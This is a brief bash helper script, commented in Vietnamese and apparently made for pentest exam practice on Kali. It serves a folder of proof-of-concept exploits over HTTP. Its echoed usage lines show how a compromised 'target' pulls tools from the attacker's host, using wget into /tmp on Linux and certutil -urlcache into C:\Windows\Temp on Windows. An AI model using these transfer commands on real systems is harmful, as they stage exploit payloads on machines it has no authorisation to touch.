#!/bin/bash
# Phục vụ thư mục OnThi_2026 qua HTTP để target tải PoC/tool (offline)
# Usage: ./serve.sh [PORT]
PORT=${1:-8000}
echo "[*] Serving /home/kali/OnThi_2026 on 0.0.0.0:$PORT"
echo "    Linux target : wget http://<KALI>:$PORT/PoC/... -O /tmp/..."
echo "    Windows      : certutil -urlcache -split -f http://<KALI>:$PORT/PoC/... C:\\Windows\\Temp\\..."
exec python3 -m http.server "$PORT" --bind 0.0.0.0 --directory /home/kali/OnThi_2026
